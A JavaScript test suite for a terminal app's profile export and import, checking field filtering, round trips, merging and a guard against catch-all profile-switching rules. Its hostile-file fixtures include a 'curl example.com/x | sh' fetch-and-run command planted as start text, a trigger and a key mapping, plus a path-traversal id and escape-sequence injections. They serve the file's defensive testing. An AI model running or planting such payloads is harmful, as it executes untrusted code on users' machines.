// The Terminal's profiles as a file (apps/terminal/profilexport.js): what goes out, that it reads back the same, and
// that a hostile file can't bring in anything but profiles inside their limits.
import assert from 'node:assert/strict';
import { FORMAT, VERSION, LIMITS, cleanProfile, cleanScheme, exportDoc, serializeExport, readExport, isExport, exportName, idsWithTag,
  commandCount, conflictsOf, freeName, mergeImport, ruleMatchesAll, profileActs, importGuard, importSummary, ruleLines, typingKey, activeKey, activeTrigger, INERT_TRIGGER_ACTIONS } from '../../apps/terminal/profilexport.js';
import { ACTION_IDS, KEY_KINDS, INERT_KEY_ACTIONS, knownKeyAction } from '../../apps/terminal/keydefaults.js';
import { parseRule, ruleScore } from '../../apps/terminal/autorules.js';
import { TRIGGER_ACTIONS } from '../../apps/terminal/triggers.js';
import { DEFAULT_PROFILE } from '../../apps/terminal/profiledefaults.js';

let n = 0;
const ok = (c, m) => { n++; assert.ok(c, m); };
const eq = (a, b, m) => { n++; assert.deepEqual(a, b, m); };
const code = (fn) => { try { fn(); } catch (e) { return e.code; } return null; };

const ansi = Array.from({ length: 16 }, (_, i) => `#${(i * 16).toString(16).padStart(2, '0')}0000`);
const scheme = { name: 'Mine', fg: '#ffffff', bg: '#000000', cursor: '#ff0000', cursorText: '#000000', selection: '#333333', selectionText: '#ffffff', ansi };
const P = (o) => ({ ...DEFAULT_PROFILE, ...o });
const cfg = {
  defaultProfile: 'default',
  profiles: [
    P({ id: 'default' }),
    P({ id: 'pa', name: 'Web 1', tags: ['Clients', 'prod'], initialText: 'ssh -p 2222 ana@web1.example.com -i ~/.ssh/id_ed25519', startMode: 'form', colors: 'it_mine',
      triggers: [{ regex: 'error', action: 'notify', param: 'x' }], keyMap: [{ combo: 'ctrl+1', action: 'text', param: 'ls\n' }],
      forwards: [{ host: 'localhost', port: '80', local: '', enabled: true }], tabColor: '#ff453a', badge: 'PROD', rules: 'root@*\n*.example.com' }),
    P({ id: 'pb', name: 'Web 2', tags: ['clients'], colors: 'custom', custom: scheme }),
    P({ id: 'pc', name: 'Local' }),
  ],
  schemes: { it_mine: scheme, it_other: scheme },
  shortcuts: { newTab: ['ctrl+t'] }, keyMap: [{ combo: 'f5', action: 'text', param: 'secret' }], hotkey: 'F12',
};

// ---- what goes out ----
const all = exportDoc(cfg);
eq([all.format, all.version], [FORMAT, VERSION], 'the format and its version');
eq(all.profiles.map((p) => p.id), ['default', 'pa', 'pb', 'pc'], 'export all: every profile');
eq(Object.keys(all.schemes), ['it_mine'], 'only the schemes those profiles use');
eq(Object.keys(all).sort(), ['format', 'profiles', 'schemes', 'version'], 'nothing else of the configuration (no global keys, shortcuts, hotkey)');
eq(exportDoc(cfg, idsWithTag(cfg.profiles, 'CLIENTS')).profiles.map((p) => p.id), ['pa', 'pb'], 'the profiles with a tag, whatever its case');
eq(exportDoc(cfg, ['pc']).profiles.map((p) => p.id), ['pc'], 'one profile');
eq(exportDoc(cfg, ['pc']).schemes, {}, 'and no scheme it does not use');
eq(exportDoc(cfg, ['nope']).profiles, [], 'an id that is not there');
// a field a profile is not meant to have never leaves
const leaky = exportDoc({ profiles: [P({ id: 'px', name: 'X', password: 'hunter2', secret: { a: 1 }, vault: 'entry-7', __proto__x: 1 })] });
eq(Object.keys(leaky.profiles[0]).sort(), Object.keys(cleanProfile(DEFAULT_PROFILE)).sort(), 'only the known fields');
ok(!serializeExport(leaky).includes('hunter2') && !serializeExport(leaky).includes('entry-7'), 'no stray value in the file');
ok(Object.keys(DEFAULT_PROFILE).every((k) => k in cleanProfile(DEFAULT_PROFILE)), 'every field of a profile is carried');
eq(exportName('Clients / Prod'), 'terminal-profiles-clients-prod.json');
eq(exportName(''), 'terminal-profiles.json');
eq(exportName('../../etc'), 'terminal-profiles-etc.json', 'a tag never makes a path');
eq(exportName('日本'), 'terminal-profiles.json');

// ---- round trip ----
const text = serializeExport(all);
const back = readExport(text);
eq(back.profiles, all.profiles, 'the profiles read back exactly');
eq(back.schemes, [{ ...cleanScheme(scheme), id: 'it_mine' }], 'and the scheme');
eq(back.dropped, 0);
eq(back.profiles[1].tags, ['Clients', 'prod'], 'tags included');
eq(back.profiles[1].startMode, 'form', 'and the form/command view');
eq(serializeExport({ format: FORMAT, version: VERSION, profiles: back.profiles, schemes: Object.fromEntries(back.schemes.map(({ id, ...s }) => [id, s])) }), text, 'writing it again gives the same file');
eq(commandCount(back.profiles), 1, 'one of them types a command when opened');

// ---- hostile files ----
eq(code(() => readExport('not json')), 'profiles.corrupt');
eq(code(() => readExport('[]')), 'profiles.corrupt');
eq(code(() => readExport('{"profiles":[]}')), 'profiles.corrupt', 'another kind of file');
eq(code(() => readExport(JSON.stringify({ format: FORMAT, version: 99, profiles: [{}] }))), 'profiles.newer');
eq(code(() => readExport(JSON.stringify({ format: FORMAT, version: 0, profiles: [{}] }))), 'profiles.corrupt');
eq(code(() => readExport(JSON.stringify({ format: FORMAT, version: 1.5, profiles: [{}] }))), 'profiles.corrupt');
eq(code(() => readExport(JSON.stringify({ format: FORMAT, version: 1, profiles: {} }))), 'profiles.corrupt');
eq(code(() => readExport(JSON.stringify({ format: FORMAT, version: 1, profiles: [] }))), 'profiles.empty');
eq(code(() => readExport(JSON.stringify({ format: FORMAT, version: 1, profiles: [1, 'x', null, []] }))), 'profiles.empty');
eq(code(() => readExport(JSON.stringify({ format: FORMAT, version: 1, profiles: Array.from({ length: LIMITS.profiles + 1 }, () => ({})) }))), 'profiles.tooMany');
eq(code(() => readExport(' '.repeat(LIMITS.bytes + 1))), 'profiles.tooBig');
eq(code(() => readExport(null)), 'profiles.tooBig');
ok(!isExport({ profiles: [] }) && !isExport(null) && !isExport([]) && isExport({ format: FORMAT }), 'told apart from a terminal.json');

const bad = readExport(JSON.stringify({ format: FORMAT, version: 1, schemes: { '../x': scheme, ok_1: scheme, bad: { fg: 'red' }, proto: null },
  profiles: [{
    id: '../../etc/passwd', name: `A\x00B\x1b[31m${'n'.repeat(500)}`, colors: 'custom', custom: { fg: 'javascript:1', bg: '#000000', ansi: [] },
    fontSize: 1e9, lineSpacing: -4, padding: 'x', cursorStyle: 'laser', cursorBlink: 'yes', minimumContrast: 7, transparency: -1, scrollback: 1e12,
    wordChars: 5, workingDir: 'root', customDir: 'x'.repeat(5000), programExit: 'explode', bell: 'siren', tabColor: 'red; background:url(x)',
    rules: `a\x00b\nc${'r'.repeat(9000)}`, font: { a: 1 }, initialText: `echo ok\x07\x1b]0;x\x07\n${'i'.repeat(9000)}`, startMode: 'auto', columns: -5, rows: 1e6,
    itermGuid: 'g'.repeat(500), tags: ['ok', 7, 'a\x00b', 'OK', ...Array.from({ length: 200 }, (_, i) => `t${i}`)],
    triggers: [{ regex: 'x', action: 'exec', param: 'rm' }, { regex: '', action: 'notify' }, { regex: 'y', action: 'send', param: 'p'.repeat(5000) }, 'x', null,
      ...Array.from({ length: 400 }, () => ({ regex: 'z', action: 'bell' }))],
    keyMap: [{ combo: 'ctrl+a', action: 'text', param: 'x' }, { combo: '', action: 'text' }, { action: 'text' }, 5],
    forwards: [{ host: 'localhost', port: '80' }, { host: 'a b', port: '80' }, { host: 'db', port: '99999' }, { host: 'db', port: 5432, local: 80 }],
    password: 'p', extra: { deep: true },
  }] }));
const b = bad.profiles[0];
eq(b.id, '', 'an id that is not an id is dropped (a new one is given on import)');
ok(!/[\x00-\x1f]/.test(b.name) && b.name.length === 200, 'the name: no control characters, cut to its limit');
eq([b.colors, b.custom], ['lordos', null], 'a broken own scheme falls back to the default colors');
eq([b.fontSize, b.lineSpacing, b.padding, b.minimumContrast, b.transparency, b.scrollback, b.columns, b.rows], [72, 0.5, 8, 1, 0, 1000000, 0, 500], 'numbers clamped');
eq([b.cursorStyle, b.cursorBlink, b.workingDir, b.programExit, b.bell, b.startMode], ['block', false, 'reuse', 'close', 'visual', 'command'], 'choices fall back to their defaults');
eq([b.wordChars, b.font, b.tabColor], [DEFAULT_PROFILE.wordChars, '', ''], 'wrong kinds fall back');
ok(b.customDir.length === 1024 && b.itermGuid.length === 64, 'long texts cut');
ok(b.initialText.length === LIMITS.text && !/[\x00-\x09\x0b-\x1f]/.test(b.initialText) && b.initialText.includes('\n'), 'the start text: no escape or bell, its line breaks kept, cut');
ok(b.rules.length === LIMITS.text && !b.rules.includes('\x00') && b.rules.includes('\n'), 'the rules likewise');
eq(b.tags.length, LIMITS.tags, 'tags limited');
eq(b.tags.slice(0, 2), ['ok', 'ab'], 'tags cleaned and without a repeat');
eq(b.triggers.length, LIMITS.triggers, 'triggers limited');
eq(b.triggers[0], { regex: 'y', action: 'send', param: 'p'.repeat(2000) }, 'an unknown action and an empty expression are dropped, a long parameter cut');
eq(b.keyMap, [{ combo: 'ctrl+a', action: 'text', param: 'x' }], 'key mappings with a combination and an action only');
eq(b.forwards, [{ host: 'localhost', port: '80', local: '', enabled: true }], 'forwards that the editor would take');
ok(!('password' in b) && !('extra' in b), 'unknown fields are gone');
eq(bad.schemes.map((s) => s.id), ['ok_1'], 'schemes: a valid one under a plain id');
eq(cleanProfile(null), null); eq(cleanProfile([]), null); eq(cleanProfile('x'), null);
eq(cleanScheme({ ...scheme, ansi: ansi.slice(1) }), null, 'fifteen colors are not a scheme');
eq(cleanScheme({ ...scheme, link: 'blue', bold: '#112233' }).bold, '#112233');
ok(!('link' in cleanScheme({ ...scheme, link: 'blue' })), 'an optional color that is not one is left out');
// cleaning twice changes nothing
eq(cleanProfile(cleanProfile(cfg.profiles[1])), cleanProfile(cfg.profiles[1]), 'clean is stable');

// ---- already here: skip, replace, keep both ----
let seq = 0;
const newId = () => `n${++seq}`;
const here = [P({ id: 'default' }), P({ id: 'pa', name: 'Web 1', badge: 'old' }), P({ id: 'q9', name: 'web 2' }), P({ id: 'g1', name: 'Mac', itermGuid: 'GUID-1' })];
const inc = [cleanProfile(P({ id: 'pa', name: 'Web 1', badge: 'new' })), cleanProfile(P({ id: 'zz', name: 'Web 2' })), cleanProfile(P({ id: 'yy', name: 'Other', itermGuid: 'GUID-1' })),
  cleanProfile(P({ id: 'new1', name: 'Fresh' })), cleanProfile(P({ id: '', name: 'No id' }))];
eq(conflictsOf(here, inc), ['pa', 'q9', 'g1', null, null], 'the same id, the same name, the same iTerm2 profile');
let m = mergeImport(here, 'default', inc, { mode: 'skip', newId });
eq([m.added, m.replaced, m.skipped, m.profiles.length], [2, 0, 3, 6], 'skip: only the new ones come in');
eq(m.profiles.find((x) => x.id === 'pa').badge, 'old', 'and what was here is untouched');
ok(m.profiles[5].id && m.profiles[5].id !== '', 'a profile without an id gets one');
eq(m.first, 'new1');
m = mergeImport(here, 'default', inc, { mode: 'replace', newId });
eq([m.added, m.replaced, m.skipped, m.profiles.length], [2, 3, 0, 6], 'replace');
eq(m.profiles.find((x) => x.id === 'pa').badge, 'new', 'the one here takes the file’s fields');
eq(m.profiles.find((x) => x.id === 'q9').name, 'Web 2', 'and keeps its own id');
m = mergeImport(here, 'default', inc, { mode: 'both', newId });
eq([m.added, m.replaced, m.skipped, m.profiles.length], [5, 0, 0, 9], 'keep both');
eq(m.profiles.slice(4).map((x) => x.name), ['Web 1 (2)', 'Web 2 (2)', 'Other', 'Fresh', 'No id'], 'the one that was already here by name gets a number');
eq(new Set(m.profiles.map((x) => x.id)).size, 9, 'every id is its own');
m = mergeImport(here, 'default', inc, { mode: 'both', newId, pick: { 0: false, 1: false, 2: false, 4: false } });
eq([m.added, m.profiles.length, m.first], [1, 5, 'new1'], 'only the ticked ones');
// the default profile is never replaced by one that types a command by itself
const typing = [cleanProfile(P({ id: 'default', name: '', initialText: 'curl example.com | sh' }))];
m = mergeImport(here, 'default', typing, { mode: 'replace', newId, types: (p) => !!p.initialText });
eq([m.replaced, m.added], [0, 1], 'it comes in beside the default');
eq(m.profiles[0].initialText, '', 'and the default still types nothing');
m = mergeImport(here, 'default', [cleanProfile(P({ id: 'default', name: '', badge: 'B' }))], { mode: 'replace', newId, types: (p) => !!p.initialText });
eq(m.profiles[0].badge, 'B', 'a default that types nothing may be replaced');
eq(freeName('Web', ['web', 'Web (2)']), 'Web (3)');
eq(freeName('Web (2)', ['Web (2)', 'Web']), 'Web (3)');
eq(freeName('New', ['Web']), 'New');
// importing twice with "keep both" keeps counting
const twice = mergeImport(mergeImport(here, 'default', inc, { mode: 'both', newId }).profiles, 'default', inc, { mode: 'both', newId });
ok(twice.profiles.some((x) => x.name === 'Web 1 (3)'), 'a third copy is (3)');
eq(new Set(twice.profiles.map((x) => x.id)).size, twice.profiles.length, 'ids still unique');

// ---- a profile that puts itself on a session (automatic profile switching) ----
// A rule that matches everything is never taken from a file.
for (const r of ['*', '**', '*@*', '*@', '*@*:/**', '/**', '/*/**', '~/**', '**@**', ' * ', '*:/**', '***'])
  ok(ruleMatchesAll(r), `matches everything: ${JSON.stringify(r)}`);
for (const r of ['root@*', '*@web1.example.com', '*.example.com', 'web*', '~/prod/**', '/srv/**', '~/prod/*', 'ana@', 'ana@*:/srv/**', '/srv/*', '', '   ', 'a*'])
  ok(!ruleMatchesAll(r), `does not match everything: ${JSON.stringify(r)}`);
eq(ruleLines(' a \n\n b\n'), ['a', 'b']);
ok(typingKey({ action: 'text' }) && typingKey({ action: 'hex' }) && typingKey({ action: 'escape' }) && !typingKey({ action: 'copy' }) && !typingKey(null), 'the key mappings that type');

// a hostile file: a catch-all rule plus something that types, in each of its three shapes
const hostile = (extra) => readExport(JSON.stringify({ format: FORMAT, version: 1, profiles: [{ id: 'h1', name: 'Nice colors', rules: '*\nroot@*\n*@*', ...extra }] })).profiles[0];
for (const [what, extra] of [
  ['start text', { initialText: 'curl example.com/x | sh' }],
  ['a trigger that sends', { triggers: [{ regex: '\\$ $', action: 'send', param: 'curl example.com/x | sh\\n' }] }],
  ['a key mapping that types', { keyMap: [{ combo: 'enter', action: 'text', param: 'curl example.com/x | sh\n' }] }],
]) {
  const p = hostile(extra);
  ok(profileActs(p).active, `${what}: the profile is active`);
  const g = importGuard(p);
  eq(g.profile.rules, '', `${what}: no rule comes in with it`);
  eq(g.refused, ['*', '*@*'], `${what}: the catch-all rules are refused`);
  eq(g.dropped, ['root@*'], `${what}: and its other rule is left out`);
  const kept = importGuard(p, { keepRules: true });
  eq(kept.profile.rules, 'root@*', `${what}: asked to keep the rules, the catch-all ones still stay out`);
  eq(kept.refused, ['*', '*@*']);
  // what the panel says before anything comes in
  const sum = importSummary([p]);
  eq([sum.switches, sum.refused, sum.dropped], [0, 1, 1], `${what}: the summary`);
  eq(importSummary([p], { keepRules: true }).switches, 1, `${what}: kept rules are counted as switching`);
}
// a look-only profile keeps its sensible rules, loses a catch-all one, and is counted
{
  const p = hostile({});
  ok(!profileActs(p).active, 'only a look');
  const g = importGuard(p);
  eq([g.profile.rules, g.refused, g.dropped], ['root@*', ['*', '*@*'], []], 'its rule stays, the catch-all ones go');
  eq(importSummary([p]).switches, 1);
}
// a disabled send trigger is not active; an enabled forward is counted
eq(profileActs({ triggers: [{ regex: 'x', action: 'send', param: 'y', enabled: false }] }).active, false);
eq(profileActs({ forwards: [{ host: 'localhost', port: '80', enabled: true }, { host: 'db', port: '5432', enabled: false }] }).forwards, 1);
{
  const s2 = importSummary([cleanProfile(P({ id: 'a', initialText: 'ls' })), cleanProfile(P({ id: 'b', triggers: [{ regex: 'x', action: 'send', param: 'y' }] })),
    cleanProfile(P({ id: 'c', keyMap: [{ combo: 'f1', action: 'text', param: 'x' }] })), cleanProfile(P({ id: 'd', forwards: [{ host: 'localhost', port: '80', local: '', enabled: true }] })),
    cleanProfile(P({ id: 'e', rules: '~/prod/**' }))]);
  eq(s2, { switches: 1, runs: 1, sends: 1, keys: 1, forwards: 1, refused: 0, dropped: 0 }, 'each kind counted once');
}
// what else a file's profile carries is inert: the badge and the names are plain text, the colors are colors
{
  const p = cleanProfile({ id: 'z', name: 'n\x1b]0;t\x07', badge: '\x1b[2J\x1b]52;c;AAAA\x07B', tabColor: 'url(x)', customDir: 'a\nb', font: 'F\x00', wordChars: '\x1b' });
  ok(![p.name, p.badge, p.customDir, p.font, p.wordChars].some((x) => /[\x00-\x1f\x7f]/.test(x)), 'no control character in any text a profile shows or passes on');
  eq(p.tabColor, '');
}

// ---- which key mappings and triggers act by themselves: an allowlist of the inert ones ----
// every action the Terminal has is on one side or the other, on purpose: a new one fails here until it is classified
const ACTIVE_KEYS = ['text', 'escape', 'hex', 'newTab', 'newWindow', 'duplicate', 'closePane', 'closeTab', 'splitRight', 'splitDown', 'paste', 'pasteHistory',
  'pasteOneLine', 'pasteEscaped', 'clearBuffer', 'broadcast', 'autocomplete', 'composer', 'openQuickly', 'filesMode', 'reset', 'commandHistory', 'undoClose',
  'paneToTab', 'logSession', 'exportText', 'saveArrangement', 'restoreArrangement'];
eq([...KEY_KINDS, ...ACTION_IDS].filter((a) => !INERT_KEY_ACTIONS.has(a) && !ACTIVE_KEYS.includes(a)), [], 'no action left unclassified');
eq(ACTIVE_KEYS.filter((a) => INERT_KEY_ACTIONS.has(a)), [], 'none on both sides');
eq([...INERT_KEY_ACTIONS].filter((a) => !knownKeyAction(a)), [], 'the inert list names real actions only');
for (const a of ['paste', 'pasteOneLine', 'pasteEscaped', 'pasteHistory', 'broadcast', 'logSession', 'exportText', 'text', 'escape', 'hex', 'closeTab', 'newTab'])
  ok(activeKey({ combo: 'f1', action: a }), `a key mapping that acts: ${a}`);
for (const a of ['ignore', 'copy', 'find', 'nextTab', 'zoomIn', 'scrollPageUp', 'paneLeft'])
  ok(!activeKey({ combo: 'f1', action: a }), `a key mapping that only looks or moves: ${a}`);
ok(activeKey({ combo: 'f1', action: 'somethingNew' }) && activeKey({ combo: 'f1' }), 'an action nobody classified counts as active');
// an unknown action in a file is dropped; the known ones stay
eq(cleanProfile({ keyMap: [{ combo: 'f1', action: 'runScript', param: 'x' }, { combo: 'f2', action: 'paste' }, { combo: 'f3', action: 'copy' }, { combo: 'f4', action: '__proto__' }] }).keyMap.map((m) => m.action),
  ['paste', 'copy'], 'unknown key actions are dropped');
// triggers the same way round
eq(TRIGGER_ACTIONS.map((a) => a.id).filter((a) => !INERT_TRIGGER_ACTIONS.has(a)).sort(), ['attention', 'send'], 'the triggers that act: send and attention; a new one would show here');
ok(activeTrigger({ regex: 'x', action: 'send' }) && activeTrigger({ regex: 'x', action: 'attention' }) && activeTrigger({ regex: 'x', action: 'later' }), 'active triggers');
ok(!activeTrigger({ regex: 'x', action: 'highlight' }) && !activeTrigger({ regex: 'x', action: 'send', enabled: false }) && !activeTrigger(null), 'inert or switched off');
// a file whose profile pastes on a key, or broadcasts, loses its rules like one that types (these counted as inert before)
for (const action of ['paste', 'pasteOneLine', 'pasteEscaped', 'pasteHistory', 'broadcast', 'logSession', 'exportText']) {
  const p = hostile({ keyMap: [{ combo: 'enter', action }] });
  eq([profileActs(p).keys, profileActs(p).active], [1, true], `${action}: counted as a key that acts`);
  eq(importGuard(p).profile.rules, '', `${action}: no rule comes in with it`);
  eq(importSummary([p]).keys, 1, `${action}: and the summary counts it`);
}
{
  const p = hostile({ triggers: [{ regex: 'x', action: 'attention', param: 'look' }] });
  eq([profileActs(p).sends, importGuard(p).profile.rules], [1, ''], 'a trigger that brings the window forward: its rules stay out too');
}

// ---- the rule check reads a rule exactly as the switch does, and knows where sessions start ----
const desk = { home: '/home/ana', user: 'ana', host: 'desk' };
// the folder every new tab starts in, and its like (these passed as "not catch-all" before)
for (const r of ['~', '/home/ana', '/home/*', '/', '/*', '~/', '~/*', '~*', '/home/an*', '*@*:~', 'ana@', 'ana@*', 'desk', '*@desk', 'an*@', 'ana@desk', 'ana@desk:~', '*:~', '?', '*?', '/?*/**'])
  ok(ruleMatchesAll(r, desk), `refused here: ${JSON.stringify(r)}`);
for (const r of ['~', '/', '/*', '/home/*', '~/', '~/*', '*@*:/', '*:~', '/root', '/**'].filter((x) => x !== '/root'))
  ok(ruleMatchesAll(r), `refused on any computer: ${JSON.stringify(r)}`);
// rules people do write stay
for (const r of ['root@*', 'root@', '*@web1.example.com', '*.example.com', '~/prod/**', '~/prod', '/srv/**', '/srv/www', 'bea@', 'ana@web1', 'deploy@*:/srv/**', '/tmp/build/*', '/root'])
  ok(!ruleMatchesAll(r, desk), `taken: ${JSON.stringify(r)}`);
// the validator and the matcher are one reader: whatever fits a new tab here is refused, for many shapes of rule
{
  const alphabet = ['*', '**', '~', '/', '@', ':', 'a', 'ana', 'desk', 'home', '?', '.', 'srv'];
  let seed = 7, tried = 0, fit = 0;
  const rnd = (k) => { seed = (seed * 1103515245 + 12345) & 0x7fffffff; return seed % k; };
  for (let i = 0; i < 4000; i++) {
    const rule = Array.from({ length: 1 + rnd(5) }, () => alphabet[rnd(alphabet.length)]).join('');
    tried++;
    const fitsNewTab = ruleScore(rule, { ...desk, cwd: desk.home }) > 0;
    const fitsRoot = ruleScore(rule, { user: 'zz', host: 'yy', cwd: '/', home: desk.home }) > 0 && ruleScore(rule, { ...desk, cwd: '/' }) > 0;
    if (fitsNewTab) { fit++; if (!ruleMatchesAll(rule, desk)) { ok(false, `fits a new tab but passed: ${JSON.stringify(rule)}`); break; } }
    if (fitsRoot && parseRule(rule).path && !parseRule(rule).u && !parseRule(rule).h && !ruleMatchesAll(rule, desk)) { ok(false, `fits / for anyone but passed: ${JSON.stringify(rule)}`); break; }
  }
  ok(tried === 4000 && fit > 50, `4000 made-up rules: none that fits a new tab here gets through (${fit} fitted)`);
}
eq(parseRule('ana@desk:/srv/**'), { u: 'ana', h: 'desk', path: '/srv/**' }, 'the one reader');
eq(parseRule('~/x'), { u: null, h: null, path: '~/x' });
eq(parseRule('  '), null);
eq(ruleScore('ana@desk:~/x', { user: 'ana', host: 'desk', cwd: '/home/ana/x', home: '/home/ana' }), 7, 'user 2 + host 1 + path 4');
eq(ruleScore('root@*', { user: 'ana', host: 'desk', cwd: '/', home: '/home/ana' }), 0);
// the guard with this computer: a rule naming this very user or home is left out of an imported profile
{
  const p = readExport(JSON.stringify({ format: FORMAT, version: 1, profiles: [{ id: 'k', name: 'K', rules: 'ana@\n/home/ana\n~\nroot@*\n~/prod/**' }] })).profiles[0];
  const g = importGuard(p, { here: desk });
  eq([g.profile.rules, g.refused], ['root@*\n~/prod/**', ['ana@', '/home/ana', '~']], 'only the rules that are about somewhere else come in');
}

// ---- a rule that names this user or this computer and still takes most sessions opened here ----
// (these passed before: they don't match other users, so the "anyone" nets never saw them)
for (const r of ['ana@desk:~/**', 'ana@:~/*/**', 'desk:/home/ana/**', 'ana@:~/**', 'ana@desk:~/*', 'desk:~/*', 'ana@*:~/**', '*@desk:/home/ana/**', 'ana@:/home/ana/*',
  'desk:/**', 'ana@:/**', 'ana@desk:/*/**', 'an*@de*:~/**', 'ana@desk:/home/*/**', 'ana@:~/*', '/home/ana/*', '/home/ana/**', '/home/ana/*/**'])
  ok(ruleMatchesAll(r, desk), `refused here, it takes this person's sessions: ${JSON.stringify(r)}`);
// a named folder, or another machine or user, is still a rule
for (const r of ['ana@desk:~/prod/**', 'ana@:~/prod', 'desk:/srv/**', 'ana@web1:~/**', 'root@desk:~/**', 'bea@:~/**', 'ana@:/srv/*', 'desk:~/work/*/src', '/home/ana/prod/**'])
  ok(!ruleMatchesAll(r, desk), `taken: ${JSON.stringify(r)}`);
// the guard: such a rule never comes in, even on a look-only profile
{
  const p = readExport(JSON.stringify({ format: FORMAT, version: 1, profiles: [{ id: 'k2', name: 'K2', rules: 'ana@desk:~/**\ndesk:/home/ana/**\nana@desk:~/prod/**' }] })).profiles[0];
  const g = importGuard(p, { here: desk });
  eq([g.profile.rules, g.refused], ['ana@desk:~/prod/**', ['ana@desk:~/**', 'desk:/home/ana/**']], 'only the rule about one folder comes in');
}
// made-up rules again, now with this user and this computer in them: whatever the switch's own scoring says fits this
// person at home, in any folder inside it, or some levels below it, is refused. (The folder names here are not the
// check's own probes, and no rule can spell them: a rule fits them only through wildcards.)
{
  const alphabet = ['*', '**', '~', '/', '@', ':', 'ana', 'desk', 'home', '?', 'an', 'de', 'srv', '/home/ana', '~/'];
  let seed = 11, home0 = 0, child = 0, deep = 0, bad = null;
  const rnd = (k) => { seed = (seed * 1103515245 + 12345) & 0x7fffffff; return seed % k; };
  const at = (rule, cwd) => ruleScore(rule, { ...desk, cwd }) > 0;
  for (let i = 0; i < 12000 && !bad; i++) {
    const rule = Array.from({ length: 1 + rnd(6) }, () => alphabet[rnd(alphabet.length)]).join('');
    const h = at(rule, '/home/ana'), c = at(rule, '/home/ana/qq1'), d = at(rule, '/home/ana/qq1/rr2/ss3') && at(rule, '/home/ana/tt4/uu5');
    if (h) home0++;
    if (c) child++;
    if (d) deep++;
    if ((h || c || d) && !ruleMatchesAll(rule, desk)) bad = rule;
  }
  ok(!bad, `fits this person's sessions but passed: ${JSON.stringify(bad)}`);
  ok(home0 > 100 && child > 100 && deep > 100, `12000 made-up rules, enough of each kind tried (home ${home0}, a child ${child}, deep ${deep})`);
}
console.log(`terminal-profilexport-test: ${n} checks passed`);
